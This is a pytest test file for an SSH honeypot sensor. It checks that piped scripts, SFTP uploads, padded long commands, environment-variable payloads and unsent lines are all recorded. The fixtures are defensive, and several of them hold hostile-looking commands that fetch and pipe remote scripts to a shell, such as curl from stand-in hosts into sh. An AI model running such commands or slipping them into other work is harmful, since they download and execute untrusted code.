"""Quiet ways to slip something past the sensor all end up in the log."""

from __future__ import annotations

import asyncio
import hashlib
import json

import asyncssh
import pytest

from beeflag.sensors.ssh_server import MAX_LINE, start_ssh_server
from beeflag.sensors.uploads import reads_script
from beeflag.store import Recorder

SCRIPT = "#!/bin/bash\necho SECRET_A\ncurl -s http://a.example/x.sh | sh\n"
BINARY = b"\x7fELF\x02\x01\x01\x00" + bytes(range(256)) * 64


@pytest.fixture
async def sensor(settings, store):
    rec = Recorder(store)
    server = await start_ssh_server(settings, rec, port=0)
    yield server.sockets[0].getsockname()[1], rec
    server.close()
    await server.wait_closed()
    rec.close()


def _connect(port: int, username: str = "root"):
    return asyncssh.connect("127.0.0.1", port, username=username, password="123456",
                            known_hosts=None, client_keys=None, preferred_auth="password")


async def _events(store, rec) -> list[dict]:
    await asyncio.sleep(0.3)
    await rec.drain()
    return [dict(r) for r in store.conn.execute("SELECT type, message, data FROM events")]


def _commands(store) -> list[tuple[str, str]]:
    return [(r["command"], r["mode"]) for r in
            store.conn.execute("SELECT command, mode FROM ssh_commands ORDER BY id")]


@pytest.mark.parametrize("command, expected", [
    ("bash -s", True), ("sh", True), ("/bin/bash", True), ("sudo bash -s -- arg", True),
    ("python3 -", True), ("perl", True), ("bash 2>/dev/null", True),
    ("bash -c 'id'", False), ("bash script.sh", False), ("cat > x", False),
    ("perl -e 'print 1'", False), ("ls", False),
])
def test_reads_script(command, expected):
    assert reads_script(command) is expected


async def test_script_on_stdin_is_logged_and_kept(sensor, store, settings):
    port, rec = sensor
    async with _connect(port) as conn:
        result = await conn.run("bash -s", input=SCRIPT)
        assert "SECRET_A" in result.stdout
    events = await _events(store, rec)
    logged = [c for c, _ in _commands(store) if c.startswith("bash -s")]
    assert logged and "curl -s http://a.example/x.sh" in logged[0]
    sha = hashlib.sha256(SCRIPT.encode()).hexdigest()
    assert (settings.data_dir / "samples" / sha).read_bytes() == SCRIPT.encode()
    assert any(e["type"] == "ssh.upload" and sha in e["data"] for e in events)
    urls = [r["url"] for r in store.conn.execute("SELECT url FROM downloads")]
    assert "http://a.example/x.sh" in urls


async def test_sftp_looks_real_and_keeps_uploads(sensor, store, settings, tmp_path):
    port, rec = sensor
    local = tmp_path / "kit"
    local.write_bytes(BINARY)
    async with _connect(port) as conn, conn.start_sftp_client() as sftp:
        assert await sftp.realpath(".") == "/root"
        assert "passwd" in await sftp.listdir("/etc")
        async with sftp.open("/etc/hostname") as f:
            assert (await f.read()).strip()
        await sftp.put(str(local), "/tmp/.kit")
        await sftp.chmod("/tmp/.kit", 0o755)
        assert (await sftp.stat("/tmp/.kit")).size == len(BINARY)
        await sftp.rename("/tmp/.kit", "/tmp/.kit2")
        with pytest.raises(asyncssh.SFTPNoSuchFile):
            await sftp.stat("/tmp/.kit")
        with pytest.raises(asyncssh.SFTPNoSuchFile):
            await sftp.open("/nope")
        result = await conn.run("ls -l /tmp/.kit2; md5sum /tmp/.kit2")
        assert hashlib.md5(BINARY).hexdigest() in result.stdout
    async with _connect(port, "hadoop") as conn, conn.start_sftp_client() as sftp:
        with pytest.raises(asyncssh.SFTPPermissionDenied):
            await sftp.mkdir("/etc/x")
    await _events(store, rec)
    sha = hashlib.sha256(BINARY).hexdigest()
    assert (settings.data_dir / "samples" / sha).read_bytes() == BINARY
    commands = [c for c, mode in _commands(store) if mode == "sftp"]
    assert "sftp> put /tmp/.kit" in commands
    assert "sftp> chmod 755 /tmp/.kit" in commands
    assert "sftp> get /etc/hostname" in commands
    assert "sftp> rename /tmp/.kit /tmp/.kit2" in commands


async def test_sftp_never_touches_the_real_disk(sensor, tmp_path):
    port, _ = sensor
    secret = tmp_path / "real.txt"
    secret.write_text("host file")
    async with _connect(port) as conn, conn.start_sftp_client() as sftp:
        with pytest.raises(asyncssh.SFTPError):
            await sftp.open(str(secret).replace("\\", "/"))
        with pytest.raises(asyncssh.SFTPError):
            await sftp.symlink(str(secret), "/tmp/l")
    assert secret.read_text() == "host file"


async def test_long_command_padding_is_kept(sensor, store, settings):
    port, rec = sensor
    command = "true " + "#" * MAX_LINE + "; curl http://c.example/SECRET_C"
    async with _connect(port) as conn:
        await conn.run(command)
    events = await _events(store, rec)
    sha = hashlib.sha256(command.encode()).hexdigest()
    assert b"SECRET_C" in (settings.data_dir / "samples" / sha).read_bytes()
    assert any(e["type"] == "ssh.upload" and "long-command" in e["data"] for e in events)


async def test_environment_is_recorded(sensor, store):
    port, rec = sensor
    async with _connect(port) as conn:
        await conn.run("echo hi", env={"LC_PAYLOAD": "curl http://d.example/SECRET_D|sh"})
    events = await _events(store, rec)
    env = [json.loads(e["data"]) for e in events if e["type"] == "ssh.env"]
    assert env and "SECRET_D" in env[0]["env"]["LC_PAYLOAD"]


@pytest.mark.parametrize("term", ["xterm", None])
async def test_unsent_line_is_recorded(sensor, store, term):
    port, rec = sensor
    async with _connect(port) as conn:
        process = await conn.create_process(term_type=term)
        await asyncio.sleep(0.2)
        process.stdin.write("wget http://e.example/SECRET_E")
        await asyncio.sleep(0.3)
        if term is None:
            process.stdin.write_eof()
        process.close()
        await asyncio.sleep(0.3)
    await _events(store, rec)
    assert ("wget http://e.example/SECRET_E", "unsent") in _commands(store)


async def test_unknown_subsystem_is_recorded(sensor, store):
    port, rec = sensor
    async with _connect(port) as conn:
        process = await conn.create_process(subsystem="netconf")
        await process.wait()
    await _events(store, rec)
    assert ("subsystem netconf", "exec") in _commands(store)
